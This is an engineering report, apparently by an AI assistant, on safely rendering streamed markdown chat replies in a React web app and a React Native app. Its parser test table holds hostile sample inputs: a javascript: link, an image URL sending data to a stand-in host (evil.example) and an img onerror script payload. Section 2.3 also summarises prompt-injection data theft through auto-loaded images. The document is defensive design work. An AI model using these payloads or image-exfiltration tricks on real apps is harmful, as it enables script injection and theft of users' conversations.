# 44. Rendering replies: one safe reply tree in ts-core, drawn by each app

Written 2026-11-03 by Claude, after the founder asked for "the best markdown render engine" for Sakha's chat replies, as the Gemini app, ChatGPT and other leading apps have.
It covers what a reply renderer must do, what exists for the web app (React 19, Vite) and the Android app (Expo 57, React Native 0.86), what was measured here, and a recommendation in small model-free steps.
Every external fact below was read on 2026-11-03 from the page linked beside it; package facts come from the npm registry document `https://registry.npmjs.org/<name>`, weekly downloads from `https://api.npmjs.org/downloads/point/last-week/<name>` (the week 2026-10-27 to 2026-11-02), and gzipped sizes from Bundlephobia (`https://bundlephobia.com/package/<name>@<version>`), each linked in the tables.
Numbers marked "measured" were made for this report on the founder's laptop (AMD Ryzen 5 6600H, Node 26.10.0) with the repo's own rolldown and `hermesc`; the scripts lived in the session scratchpad and are described in section 6 so they can be rerun.

## 0. Summary

1. Today neither app parses markdown: the web app puts the whole reply in one `<p>` and the phone app in one `<Text>` ([web Chat.tsx](../../apps/web/src/pages/Chat.tsx), [mobile Chat.tsx](../../apps/mobile/src/Chat.tsx)), so any `**`, `-` or `|` the model writes shows as raw marks.
2. The prompt asks for plain words only in spoken turns (`SPOKEN` in [chat.py](../../packages/core-py/src/pa_sakha_core/chat.py)); typed turns have no rule, so markdown can reach the screen today, and the same raw marks go to read aloud, copy and the screen reader label.
3. The safety rule decides the design: a reply may carry someone else's words, so nothing in it may load or run without a tap; every parser read here passes `javascript:` links, remote images and raw HTML through as nodes (measured, section 6.3), and Streamdown's defaults let images load on render ([Streamdown security](https://streamdown.ai/docs/security)).
4. The recommendation is one parser in `packages/ts-core` that turns markdown into a small closed tree of Sakha's own types (paragraph, heading, list, quote, code, table, rule; text, bold, italic, struck, inline code, link), with images, HTML and unsafe links turned into plain text or tap-only links there, once, for both apps.
5. The parser is marked's lexer (MIT, no dependencies, 14,274 bytes gzipped and 120,780 bytes of Hermes bytecode, measured), which is the same lexer Streamdown uses to split a reply into blocks ([streamdown 2.7.1 dist](https://unpkg.com/streamdown@2.7.1/dist/chunk-7TTQLYRW.js)).
6. Streaming: finished blocks are kept by their source text and never redrawn; only the last block is tidied with remend (Vercel, Apache-2.0, no dependencies, 5,657 bytes gzipped, measured) and a short rule that holds back a half-written table header or block marker.
7. Each app draws the tree with its own small component: semantic HTML on the web (tables in a sideways-scrolling region, code with a copy button), nested `<Text>` and `ScrollView` on the phone; links open only after a sheet that shows the full address.
8. Not chosen now: Streamdown (153,940 bytes gzipped and needs Tailwind, which the web app does not use), react-markdown plus remark-gfm (about 44 kB gzipped and web only), react-native-enriched-markdown (native and fast, but images load natively with no documented off switch, it renders HTML `<video>` tags, and its streaming partner needs a Metro patch).
9. Both weight budgets must rise in the change that adds the parser: the web build is at 98,916 of 110,000 bytes and the Android bundle at 3,460,924 of 3,500,000 bytes (measured on the working tree, 2026-11-03), and no markdown parser fits in either headroom.
10. Syntax colouring and math are left out of the first version: highlight.js through lowlight is 288,674 bytes gzipped and KaTeX 77,024, each larger than the whole web app's headroom, for content a personal assistant rarely writes.
11. Devanagari: CommonMark's rules hold for it, with two effects worth tests: bold closed right after a danda and followed by a letter stays literal, and a list numbered in Devanagari digits is a paragraph, not a list (measured in both marked and micromark, section 6.3).
12. If the JavaScript renderer proves too slow on a 2 GB emulator, the fallback is react-native-enriched-markdown fed with markdown written back from the safe tree, so its native speed comes without its loading behaviour.

## 1. What the apps do today

- Web: `<p lang={scriptOf(m.text)}>{m.text}</p>` inside the message `<li>`, with a visually hidden "Sakha:" prefix; `scriptOf` marks Devanagari text `und-Deva` so a screen reader reads it as Devanagari ([Chat.tsx](../../apps/web/src/pages/Chat.tsx)).
- Phone: a `Pressable` with ``accessibilityLabel={`Sakha: ${m.text}`}`` around one `<Text>` holding `m.text`; copy puts `m.text` on the clipboard and read aloud speaks it ([Chat.tsx](../../apps/mobile/src/Chat.tsx)).
- Shared: [stream.ts](../../packages/ts-core/src/stream.ts) hands each app the reply "as far as it has been written" on every `text` event, and [aloud.ts](../../packages/ts-core/src/aloud.ts) cuts that text into sentences to speak while the rest is written.
  Nothing in `packages/ts-core` parses markdown; the Memory page shows a compiled page's markdown in a `<pre>` as source.
- Prompt: spoken turns get "with no list, heading, table or markdown"; typed turns have no format rule ([chat.py](../../packages/core-py/src/pa_sakha_core/chat.py)).
- The eval results kept in `evals/results` hold no chat replies to count markdown in (a read-only scan of 133 reply-like strings found none, and none were chat turns), so how often typed replies carry markdown today is not known (section 9).
- Themes: one set of light and dark tokens serves both apps ([tokens.ts](../../packages/ui/src/tokens.ts)); the web font stack is Anek Latin and Anek Devanagari, then Noto Sans Devanagari; the phone uses the system font.

## 2. What a reply renderer must do

### 2.1 Streaming without flicker or half syntax

- Re-parsing the whole text and resetting `innerHTML` on every chunk re-renders everything; Chrome's guidance is to append and to use a streaming-aware parser, and to sanitize the accumulated output, not single chunks, since dangerous markup can be split across chunks ([Chrome for Developers, render LLM responses, 2025-01-21](https://developer.chrome.com/docs/ai/render-llm-responses)).
- Half syntax: an unclosed `**` shows as marks until it closes, a half link shows its bracket, a half table shows pipes and then jumps into a table.
  remend closes bold, italic, inline code and strikethrough, and turns a half link into a placeholder or plain text ([Streamdown, unterminated block parsing](https://streamdown.ai/docs/termination)).
- An unclosed code fence is already a code block running to the end of the text under CommonMark, in both marked and micromark (measured, section 6.3), so fences need no repair.
- Block memoisation: Streamdown splits the reply into blocks and memoises each, so "only blocks with changed content are re-rendered" ([Streamdown, memoization](https://streamdown.ai/docs/memoization)); its block split is marked's `Lexer.blockTokens` ([dist file](https://unpkg.com/streamdown@2.7.1/dist/chunk-7TTQLYRW.js)).

### 2.2 The elements

- Headings, paragraphs, bulleted and numbered lists (nested), block quotes, rules, bold, italic, strikethrough, inline code, fenced code, GFM tables.
- Tables wider than a phone scroll sideways in their own region; the page never does.
- Code blocks: monospace, sideways scroll, a copy button; colouring is optional (section 4.3).
- Math: worth leaving out for a life-admin assistant at this weight (section 4.3); `$` stays text.

### 2.3 Links and pictures

- A link shows its address (at least its host) and opens only when tapped, after a sheet with the full address, "Open" and "Copy"; Streamdown ships such a sheet and calls it "similar to ChatGPT's implementation" ([Streamdown, link safety](https://streamdown.ai/docs/link-safety)).
- Only `https`, `http`, `mailto` and `tel` become links; anything else (`javascript:`, `data:`, `file:`, app schemes, relative paths) is shown as text.
  react-markdown's own default allows `http`, `https`, `irc`, `ircs`, `mailto` and `xmpp` and relative URLs ([react-markdown readme](https://github.com/remarkjs/react-markdown#defaulturltransformurl)).
- A picture in a reply is never fetched: an image URL with data in its query is the known way to steal a conversation through prompt injection, fetched "as soon as the message renders, with no user action" ([Streamdown security](https://streamdown.ai/docs/security)); ChatGPT added a server check for it in December 2023 and it was bypassed more than once ([Embrace The Red, 2023](https://embracethered.com/blog/posts/2023/openai-data-exfiltration-first-mitigations-implemented/), [Tenable TRA-2025-06](https://www.tenable.com/security/research/tra-2025-06), [Embrace The Red, 2026](https://embracethered.com/blog/posts/2026/data-exfiltration-mitigation-paper-by-openai/)).
  Sakha shows it as a tap-only link reading "Picture: <alt text> (<host>)".
- No raw HTML: react-markdown escapes or drops it by default and needs `rehype-raw` to render it ([react-markdown, appendix A](https://github.com/remarkjs/react-markdown#appendix-a-html-in-markdown)); marked "does not sanitize the output HTML" ([marked](https://marked.js.org/)), which does not matter when no HTML is ever produced.
- This is the client side of ADR [0010](../adr/0010-agent-safety.md) and [0030](../adr/0030-turn-state-that-survives.md): a reply can quote a calendar title or a forwarded message, and the renderer must not turn those words into a request.

### 2.4 Devanagari and Nepali digits

- An ordered list marker in CommonMark is 1 to 9 ASCII digits followed by `.` or `)` ([CommonMark 0.31.2, list items](https://spec.commonmark.org/0.31.2/#ordered-list-marker)), so "१. पहिलो" is a paragraph, which is right: the renderer shows what was written.
- Figures must never be changed by the renderer: the server maps the masker's handles back to the real figures, and the text the app gets is final (CLAUDE.md, `LlmRuntime`).
  Only the markers the renderer draws itself (numbers of a list) may follow the reply's script; CSS has `list-style-type: devanagari` ([MDN](https://developer.mozilla.org/en-US/docs/Web/CSS/list-style-type)), and on the phone the marker is text the component writes.
- Bold and danda: a closing `**` preceded by punctuation (Unicode P or S) must be followed by whitespace or punctuation to close ([CommonMark 0.31.2, right-flanking](https://spec.commonmark.org/0.31.2/#right-flanking-delimiter-run)); the danda "।" is punctuation, so `**यो काम हो।**अब` stays literal while `**यो काम हो।** अब` is bold (measured in both parsers).
  This is the same rule that troubles Chinese and Japanese, for which Streamdown carries a CJK plugin ([Streamdown docs index](https://streamdown.ai/llms.txt)); for Nepali a space after the danda is the usual writing, so a test pins the behaviour rather than a fix.
- Shaping: Devanagari conjuncts and matras are shaped across a whole run of text; the renderer must never put each streamed token or word in its own element, which Streamdown's optional per-word fade does with `<span>` elements ([Streamdown, animation](https://streamdown.ai/docs/animation)).
  Whether a browser shapes across such spans is in section 9; not splitting removes the question.
- Each block keeps `lang` from the existing `scriptOf`, per block rather than per reply, since a reply can mix scripts.

### 2.5 Themes and accessibility

- Colours come from the shared tokens (`text`, `textMuted`, `surface`, `surfaceMuted`, `border`, `accent`) so light and dark follow the person's palette.
- Web: semantic HTML (`h3` and below, `ul`, `ol`, `table` with `th`, `pre`, `a`); the table's scroll region gets `role="region"`, a label and `tabindex="0"` so it can be scrolled by keyboard.
- Phone: React Native 0.88's docs list `role` values `heading`, `link`, `list` and `listitem` and no table role ([React Native accessibility](https://reactnative.dev/docs/accessibility)).
  The reply's `Pressable` label is today the raw text; it becomes the tree's plain text, and links need their own way to be reached by TalkBack (section 9).

## 3. How the leading apps do it (what is public)

- ChatGPT web: a reverse-engineering write-up from 2023 found react-markdown and "mdastPlugins" in the minified source, and KaTeX fonts on OpenAI's CDN ([everything-chatgpt](https://github.com/terminalcommandnewsletter/everything-chatgpt)); it is old and partly guesswork.
  OpenAI's image check (`url_safe`) shows that ChatGPT renders model-written images and then had to police them (section 2.3 sources).
- Vercel's AI SDK cookbook now renders streamed chat with Streamdown and says it "memoizes Markdown blocks so unchanged blocks can skip re-rendering" ([AI SDK cookbook](https://ai-sdk.dev/cookbook/next/markdown-chatbot-with-memoization)).
- Chrome's guidance (section 2.1) names the streaming-markdown parser ([GitHub](https://github.com/thetarnav/streaming-markdown)) and DOMPurify.
- Gemini and Claude: no public statement was found of what renders their replies on the web or on Android (section 9).
- Software Mansion's react-native-enriched-markdown is the newest serious React Native renderer: native text, md4c parsing, tree-sitter code colouring, VoiceOver and TalkBack support, GFM tables with sideways scrolling ([enriched-markdown README](https://github.com/software-mansion/enriched-markdown/blob/main/packages/react-native-enriched-markdown/README.md), [TEXT.md](https://github.com/software-mansion/enriched-markdown/blob/main/docs-md/TEXT.md)).

## 4. Web options

### 4.1 Packages (checked 2026-11-03)

| Package | Latest | Licence | Released | Weekly downloads | Gzipped, with dependencies |
|---|---|---|---|---|---|
| [react-markdown](https://registry.npmjs.org/react-markdown) | 10.1.0 | MIT | 2025-03-07 | [53,523,343](https://api.npmjs.org/downloads/point/last-week/react-markdown) | [34,090](https://bundlephobia.com/package/react-markdown@10.1.0) |
| [remark-gfm](https://registry.npmjs.org/remark-gfm) | 4.0.1 | MIT | 2025-02-10 | [65,151,088](https://api.npmjs.org/downloads/point/last-week/remark-gfm) | [9,811](https://bundlephobia.com/package/remark-gfm@4.0.1) |
| [streamdown](https://registry.npmjs.org/streamdown) | 2.7.1 | Apache-2.0 | 2026-10-19 | [10,621,236](https://api.npmjs.org/downloads/point/last-week/streamdown) | [153,940](https://bundlephobia.com/package/streamdown@2.7.1) |
| [remend](https://registry.npmjs.org/remend) | 1.4.0 | Apache-2.0 | 2026-09-30 | [16,007,464](https://api.npmjs.org/downloads/point/last-week/remend) | [5,865](https://bundlephobia.com/package/remend@1.4.0) |
| [marked](https://registry.npmjs.org/marked) | 18.1.3 | MIT | 2026-11-02 | [121,948,610](https://api.npmjs.org/downloads/point/last-week/marked) | [14,648](https://bundlephobia.com/package/marked@18.1.3) |
| [markdown-it](https://registry.npmjs.org/markdown-it) | 15.0.3 | MIT | 2026-10-16 | [38,757,625](https://api.npmjs.org/downloads/point/last-week/markdown-it) | [40,794](https://bundlephobia.com/package/markdown-it@15.0.3) |
| [mdast-util-from-markdown](https://registry.npmjs.org/mdast-util-from-markdown) (micromark) | 2.1.0 | MIT | 2026-10-03 | [87,446,109](https://api.npmjs.org/downloads/point/last-week/mdast-util-from-markdown) | [15,730](https://bundlephobia.com/package/mdast-util-from-markdown@2.1.0) |
| [markdown-to-jsx](https://registry.npmjs.org/markdown-to-jsx) | 9.10.4 | MIT | 2026-10-28 | [6,117,793](https://api.npmjs.org/downloads/point/last-week/markdown-to-jsx) | [28,104](https://bundlephobia.com/package/markdown-to-jsx@9.10.4) |
| [streaming-markdown](https://registry.npmjs.org/streaming-markdown) | 0.2.15 | MIT | 2025-05-04 | [21,898](https://api.npmjs.org/downloads/point/last-week/streaming-markdown) | [4,479](https://bundlephobia.com/package/streaming-markdown@0.2.15) |
| [rehype-harden](https://registry.npmjs.org/rehype-harden) | 1.1.8 | MIT | 2026-02-19 | [10,310,862](https://api.npmjs.org/downloads/point/last-week/rehype-harden) | [2,077](https://bundlephobia.com/package/rehype-harden@1.1.8) |

All licences are on the allowed list of ADR [0014](../adr/0014-dependency-license-policy.md).
marked 18.1.3 was less than a day old at the check, so pnpm's one-day rule would refuse it; 18.1.2 (2026-10-26) is the release to pin until then ([registry](https://registry.npmjs.org/marked)).

### 4.2 What each would mean here

- **react-markdown + remark-gfm**: the reference for React, safe by default (no raw HTML, a URL filter), with `components` to replace `img` and `a`; about 44 kB gzipped together, so 98,916 + 44,000 bytes is well over the 110,000 budget, and it serves the web only, so the phone needs a second parser with its own rules.
  It parses with micromark, which re-parses a 4 kB reply in 6.1 ms against marked's 0.78 ms (measured, section 6.2).
- **Streamdown**: the strongest streaming package on the web (remend, block memoisation, link sheet, Shiki colouring as a plugin, KaTeX, Mermaid), but 153,940 bytes gzipped, it "uses Tailwind CSS for styling" and lists Tailwind as a requirement ([getting started](https://streamdown.ai/docs/getting-started)), which the web app does not use, and its defaults allow every image, link and protocol and raw HTML through `rehype-raw` ([security](https://streamdown.ai/docs/security)).
  Sakha would pay for and then switch off most of it.
- **marked**: zero dependencies, a lexer that returns a token tree, 100% of most CommonMark 0.31 sections and 99% of GFM 0.29 by its own count ([marked](https://marked.js.org/)); it leaves entities such as `&amp;` undecoded in text tokens (measured), so the tree builder decodes them.
- **micromark (mdast)**: the most exact parser ("100% to CommonMark", 100% GFM, per its [readme](https://github.com/micromark/micromark)); slower and, under React Native's export condition, it bundles the full entity table (29,845 bytes gzipped and 174,133 bytes of bytecode, measured).
  Its browser build decodes entities with `document.createElement`, which does not exist in Hermes, so the React Native build differs from the web build (measured: the browser build threw "document is not defined" under Node).
- **streaming-markdown**: tiny and append-only into the DOM, which suits plain DOM pages; it writes DOM nodes itself, so it would fight React and gives nothing to the phone.
- **markdown-it**: solid, but 40,794 bytes gzipped and an HTML-string output.

### 4.3 Colouring and math

| Package | Latest | Licence | Released | Weekly downloads | Gzipped |
|---|---|---|---|---|---|
| [shiki](https://registry.npmjs.org/shiki) | 4.6.0 | MIT | 2026-11-02 | [36,342,293](https://api.npmjs.org/downloads/point/last-week/shiki) | [65,418 main chunk](https://bundlephobia.com/package/shiki@4.6.0), grammars extra |
| [lowlight](https://registry.npmjs.org/lowlight) (highlight.js) | 3.3.0 | MIT | 2024-12-14 | [18,944,634](https://api.npmjs.org/downloads/point/last-week/lowlight) | [288,674](https://bundlephobia.com/package/lowlight@3.3.0) |
| [prismjs](https://registry.npmjs.org/prismjs) | 1.30.0 | MIT | 2025-03-10 | [46,783,816](https://api.npmjs.org/downloads/point/last-week/prismjs) | not looked up |
| [katex](https://registry.npmjs.org/katex) | 0.19.1 | MIT | 2026-10-23 | [40,933,462](https://api.npmjs.org/downloads/point/last-week/katex) | [77,024](https://bundlephobia.com/package/katex@0.19.1) |

The budget counts every JavaScript file the web build writes (`gzip -9 -c apps/web/dist/assets/*.js` in [check.sh](../../tools/check.sh)), so a lazily loaded chunk still counts.
None of these fits; a plain monospace block with a copy button is the first version.

## 5. React Native options (checked 2026-11-03)

| Package | Latest | Licence | Released | Weekly downloads | Parser, how drawn |
|---|---|---|---|---|---|
| [react-native-markdown-display](https://registry.npmjs.org/react-native-markdown-display) | 7.0.2 | MIT | 2023-12-11 | [1,302,257](https://api.npmjs.org/downloads/point/last-week/react-native-markdown-display) | markdown-it, JS components |
| [@ronradtke/react-native-markdown-display](https://registry.npmjs.org/@ronradtke%2Freact-native-markdown-display) | 9.0.3 | MIT | 2026-06-29 | [160,024](https://api.npmjs.org/downloads/point/last-week/@ronradtke/react-native-markdown-display) | markdown-it, JS components, `MarkdownStream` |
| [react-native-marked](https://registry.npmjs.org/react-native-marked) | 8.3.3 | MIT | 2026-10-27 | [199,435](https://api.npmjs.org/downloads/point/last-week/react-native-marked) | marked, a `FlatList` of components, 42,184 bytes gzipped ([Bundlephobia](https://bundlephobia.com/package/react-native-marked@8.3.3)) |
| [react-native-enriched-markdown](https://registry.npmjs.org/react-native-enriched-markdown) | 1.1.1 | MIT | 2026-10-06 | [1,068,258](https://api.npmjs.org/downloads/point/last-week/react-native-enriched-markdown) | md4c in native code, native text views |
| [react-native-streamdown](https://registry.npmjs.org/react-native-streamdown) | 0.3.0 | MIT | 2026-09-04 | [648,182](https://api.npmjs.org/downloads/point/last-week/react-native-streamdown) | remend on a worklet thread, then enriched-markdown |
| [react-native-worklets](https://registry.npmjs.org/react-native-worklets) | 0.13.1 | MIT | 2026-10-26 | [13,125,977](https://api.npmjs.org/downloads/point/last-week/react-native-worklets) | peer of react-native-streamdown, React Native 0.86 to 0.88 |

- **react-native-markdown-display**: the most used, but its last release is from December 2023; images are allowed by a list of URL prefixes (`allowedImageHandlers`), so they load by default ([readme](https://github.com/iamacup/react-native-markdown-display)).
- **The Radtke fork**: maintained, adds `MarkdownStream`, but pulls in `@react-native-vector-icons/material-design-icons` and `prism-react-renderer` ([registry](https://registry.npmjs.org/@ronradtke%2Freact-native-markdown-display)); images also load through URL handlers ([readme](https://github.com/RonRadtke/react-native-markdown-display)).
- **react-native-marked**: built on marked, which is Sakha's parser choice anyway, treats HTML as plain text, and renders images ([readme](https://github.com/gmsgowtham/react-native-marked)); it brings `react-native-reanimated-table` 0.0.2 from 2023 and its own renderer API, and the phone would still draw links and pictures differently from the web.
- **react-native-enriched-markdown**: native rendering with text selection, VoiceOver and TalkBack, GFM tables with sideways scrolling, streaming modes that hide or progressively show tables and code blocks ([MARKDOWN_STREAMING.md](https://github.com/software-mansion/enriched-markdown/blob/main/docs-md/MARKDOWN_STREAMING.md)); requires the New Architecture, supports React Native 0.86 in 1.1.x, and does not run in Expo Go ([README](https://github.com/software-mansion/enriched-markdown/blob/main/packages/react-native-enriched-markdown/README.md)).
  Against it here: remote images are fetched natively, with request headers and a cache, and the API reference lists no prop that turns images off ([API_REFERENCE.md](https://github.com/software-mansion/enriched-markdown/blob/main/docs-md/API_REFERENCE.md)); it plays "block-level videos via HTML `<video>` tag"; a `postinstall` script downloads native assets, which pnpm blocks by default; native video adds "Media3 ExoPlayer (~2-3 MB) on Android" unless `enableVideo` is false ([README](https://github.com/software-mansion/enriched-markdown/blob/main/packages/react-native-enriched-markdown/README.md)).
- **react-native-streamdown**: runs remend off the JavaScript thread with worklets "Bundle Mode", which needs Babel and Metro changes and a Metro patch, "Without the patch ... expect a few extra reloads", and the one-shot release bundle "requires the patch" ([README](https://github.com/software-mansion-labs/react-native-streamdown#readme)); remend takes 0.12 ms on a 4 kB reply (measured), so a second thread buys little for replies of Sakha's length.

## 6. Measurements made for this report

### 6.1 Weight

The three entries were bundled with the repo's rolldown (`--minify --format iife`) and compiled with the repo's `hermesc -emit-binary -O` (`hermes-compiler` 250829098.0.17).

| What | Minified bytes | Gzipped bytes | Hermes bytecode bytes |
|---|---|---|---|
| marked 18.1.3, `Lexer` with GFM | 48,851 | 14,274 | 120,780 |
| micromark: `mdast-util-from-markdown` 2.1.0 with GFM tables and strikethrough, React Native condition | 94,402 | 29,845 | 174,133 |
| remend 1.4.0 | 16,033 | 5,657 | 51,163 |
| Web app today, `vite build` | | 98,916 of 110,000 | |
| Android bundle today, `expo export --platform android` | | | 3,460,924 of 3,500,000 |

The web and Android figures were taken on the working tree of 2026-11-03, which held uncommitted phone and voice changes from another session; the budgets were set in report [28](28-weight-latency-and-fault-tolerance.md) at 81,793 and 2,939,120 bytes.

### 6.2 Speed (desktop V8, not a phone)

A 4,256-character reply mixing Devanagari and English paragraphs, a list, a table and a code block, parsed whole, and then re-parsed at every 4 characters as a stream would (1,064 times):

| Parser | One parse | All 1,064 re-parses |
|---|---|---|
| marked | 0.78 ms | 430 ms |
| micromark (mdast) | 6.1 ms | 2,928 ms |
| remend (string pass only) | 0.12 ms | 68 ms |

Hermes on a low-end phone will be several times slower than this (section 9), which is why only the last block is parsed again (section 7.2).

### 6.3 What the parsers make of Sakha's cases

| Input | marked 18.1.3 | micromark | remend |
|---|---|---|---|
| `**यो काम हो।**अब अर्को` | literal text | literal text | unchanged |
| `**यो काम हो।** अब अर्को` | bold, then text | bold, then text | unchanged |
| `१. पहिलो` and `२. दोस्रो` on two lines | paragraph | paragraph | unchanged |
| `[tap](javascript:alert(1))` | link to `javascript:` | link to `javascript:` | unchanged |
| `![x](https://evil.example/p?d=secret)` | image node | image node | unchanged |
| `a <img src=x onerror=alert(1)> b` | inline HTML token | `html` node | unchanged |
| `a &amp; b &copy;` | text left as `&amp;` and `&copy;` | decoded to `&` and the copyright sign | unchanged |
| text, then an unclosed fence | code block to the end | code block to the end | unchanged |
| `\| a \| b \|` then `\|--` | paragraph with pipes | paragraph with pipes | unchanged |
| `आज **दस बजे` | | | closes the bold |
| `[Bhojan Griha](https://exa` | | | `streamdown:incomplete-link` placeholder |
| `![photo](https://evil.example/p?d=` | | | `streamdown:incomplete-image` placeholder |

So no parser is the safety boundary; the tree builder is.
The half table is the one case remend leaves to the renderer, which is why the tidy step holds back a trailing table header until its separator line arrives, as enriched-markdown's `tableMode: 'hidden'` does.

## 7. One tree for both apps

### 7.1 The tree

`packages/ts-core/src/reply.ts` (new) exports `readReply(markdown, { final })` returning a list of blocks, and `plainText(blocks)`.

- Blocks: `paragraph`, `heading` (levels 1 to 6 drawn as at most three sizes), `list` (ordered, start, items of blocks), `quote`, `code` (language label, text), `table` (header, rows, column alignment), `rule`.
- Inlines: `text`, `strong`, `emphasis`, `delete`, `code`, `break`, `link` (`href`, `label`, `host`).
- Turned safe in the builder, once: an image becomes a `link` labelled "Picture: <alt>" (never an image); inline and block HTML become `text` with their source showing; a link whose scheme is not `https`, `http`, `mailto` or `tel`, or whose URL does not parse, becomes `text`; entities are decoded; a footnote or a task list item becomes plain text with its marker.
- Each block carries its source text as a key and its `lang` (`und-Deva` when it holds Devanagari), so the apps memoise blocks by key and screen readers get the right language per block.
- `plainText` gives what read aloud, copy, the reply's accessibility label and the report button's label use, so no `**` is ever spoken or copied.

The tree is plain data with no React in it, so ts-core stays free of UI and both apps draw it with their own primitives.

### 7.2 Streaming

- On each `show(written)` the builder lexes only the text after the last block it has already finished; a block is finished when another block has started after it.
  Finished blocks are kept as they were and keep their keys, so React never redraws them.
- The last block goes through remend with `linkMode: 'text-only'` and then a short hold-back rule: a trailing line that is only a block marker (`#`, `-`, `1.`, `>`, a fence's backticks) or a table header without its separator line is not shown yet.
- When the turn's `done` event arrives, the reply is read once more with `final: true`, which replaces the streamed tree, as `watchTurn` already replaces the streamed text.
- Link reference definitions (`[a]: https://...`) can change earlier blocks; Streamdown checks for them separately ([dist file](https://unpkg.com/streamdown@2.7.1/dist/chunk-7TTQLYRW.js)); the builder does the same and, when one is present, reads the whole text again.
- Rendering is limited to one update per animation frame on the web and one per 50 ms on the phone, so a burst of tokens is one redraw.

### 7.3 The two components

- Web, `apps/web/src/pages/ReplyText.tsx`: semantic elements, tables in a `div` with `overflow-x: auto`, `role="region"`, `tabindex="0"` and a label; code in `pre` with a copy button; links as `<a href rel="noopener noreferrer" target="_blank">` whose click opens a small sheet with the full address and "Open" and "Copy"; the host shown in muted text after the label; ordered lists in a Devanagari reply drawn with `list-style-type: devanagari`.
- Phone, `apps/mobile/src/ReplyText.tsx`: one `<Text selectable>` per paragraph or heading with nested `<Text>` for inline styles (one native text layout, so Devanagari shaping is untouched by the spans); list rows as a marker `Text` and a body; tables and code in a horizontal `ScrollView`; links as nested `Text` with `role="link"` that opens the same sheet and then `Linking.openURL`; headings with `role="heading"`.
- No `<img>` or `<Image>` is ever created from a reply; a test holds that in each app.

### 7.4 Cost

- Code: the builder and its tests in ts-core, two components of a few hundred lines each, a link sheet in each app, and the plain text switch in read aloud, copy and labels.
- Weight: marked plus remend plus the builder is about 21 kB gzipped on the web and about 175 kB of bytecode on the phone (section 6.1, plus an estimate for the builder), so the web budget goes to about 125,000 bytes and the Android budget to about 3,700,000 bytes, raised in the same change with the reason, as [check.sh](../../tools/check.sh) asks.
- One shared tree means one place where pictures, HTML and links are made safe, tested once under Vitest, instead of two renderers' options kept in step.

### 7.5 The lighter alternative, and why not

A hand-written parser for the subset Sakha uses (bold, italic, lists, tables, code) would weigh perhaps 3 to 5 kB and fit inside today's web headroom, but it would mis-read edge cases that CommonMark settles (nested lists, emphasis rules, fences inside lists) and become code to maintain for years; the founder's bar puts quality and long-term maintainability above development cost, and marked is 14 kB.

## 8. Recommendation and steps

Each step is a separate change, passes `tools/check.sh` with the stages it touches, and needs no model call.

1. **The tree.** Add marked (pinned, at least a day old) and remend to `packages/ts-core`; write `readReply` and `plainText` with Vitest cases from section 6.3 plus: a nested list, a table with alignment, a long URL, mixed Devanagari and English bold, a code block with a language, a quote holding a list.
   Verify: every case's tree; no node of type image or HTML exists in any output; a fuzz over every prefix of 30 sample replies never throws.
2. **Streaming stability.** Add the tail-only re-read, remend on the last block and the hold-back rule.
   Verify: for every prefix of each sample, the finished blocks equal the first blocks of the final tree (no finished block ever changes), and the shown plain text never contains `**`, a lone backtick or `](` that the final text does not.
3. **Weight.** Build both apps; raise `WEB_JS_GZIP` and `ANDROID_BUNDLE` in [check.sh](../../tools/check.sh) to the measured sizes plus a margin, with the reason in the commit message.
   Verify: `tools/check.sh typescript mobile` passes and prints the new numbers.
4. **Web component.** `ReplyText` replaces the `<p>` in the chat; the link sheet; the copy button on code.
   Verify: Vitest with jsdom (no `img` element, no `href` outside the allowed schemes, a link click opens the sheet and does not navigate, the table sits in a labelled scroll region); a Playwright spec against the e2e server whose fake model (`FunctionModel` in `services/api/tests/e2e_server.py`) streams a canned markdown reply, with screenshots at 400 px and desktop width in light and dark.
5. **Phone component.** `ReplyText` replaces the reply `<Text>`; the sheet; `role` on headings and links.
   Verify: jest-expo tests (no `Image` rendered, links open the sheet first, tables scroll horizontally), `tools/check.sh mobile`.
6. **Plain text everywhere else.** Read aloud, copy, the reply's accessibility label and the report label take `plainText`.
   Verify: the existing `aloud` tests plus one where a markdown reply is spoken without marks.
7. **Speed on a weak phone.** Stream the canned 4 kB reply from the e2e server into a release build on the 2 GB emulator of report [28](28-weight-latency-and-fault-tolerance.md), not on the founder's phone, which listens on launch.
   Verify: no update takes more than one 60 Hz frame (about 16 ms) of JavaScript work at the end of the reply; if it fails, take the fallback below.
8. **Later, behind the eval bar (ADR [0027](../adr/0027-eval-program-as-release-gate.md)), not model-free:** a prompt line for typed turns saying which markdown Sakha may use (short lists, bold, small tables; no images, no HTML, headings only for long answers), measured on the dogfood personas before it ships.

Fallback for the phone: keep the shared tree, write it back to markdown with images and HTML already gone, and draw it with react-native-enriched-markdown (with `enableVideo`, `enableMath` and code colouring off), accepting its native weight, its `postinstall` assets under pnpm and the Expo prebuild; links still go through `onLinkPress` to the sheet.

Not doing: Streamdown, KaTeX, Mermaid, Shiki or highlight.js, per-word fade animation, link previews or unfurling, and any image display from a reply.

## 9. Not verified

- How often typed replies carry markdown today: no stored chat replies were found to count; the next dogfood run's output can be scanned the same way.
- Speed on Hermes on a real low-end phone: section 6.2 is V8 on a laptop; Hermes runs precompiled bytecode ([React Native, Hermes](https://reactnative.dev/docs/hermes)) and its speed on a 2 GB device for this parser was not measured.
- The size of the Android download (APK or bundle) with or without enriched-markdown; only the Hermes bundle is budgeted.
- Whether TalkBack reaches each link inside a nested `<Text>` on React Native 0.86 as a separate item; the React Native accessibility page says nothing about it ([React Native accessibility](https://reactnative.dev/docs/accessibility)).
- Whether Chrome and Firefox shape Devanagari conjuncts across inline element boundaries; the design avoids such boundaries inside words.
- What renders replies in the Gemini app, Gemini on the web and Claude: no first-party statement was found; the ChatGPT stack in section 3 is a 2023 outside reading.
- Whether react-native-enriched-markdown's image loading can be turned off by a setting not in its API reference; the fallback strips images before it sees the text, so it does not depend on one.
- marked's handling of every GFM autolink case: its own page reports 15 of 19 autolink examples passing ([marked](https://marked.js.org/)); bare URLs that it misses stay text, which is safe.
- The builder's own size was estimated, not measured.
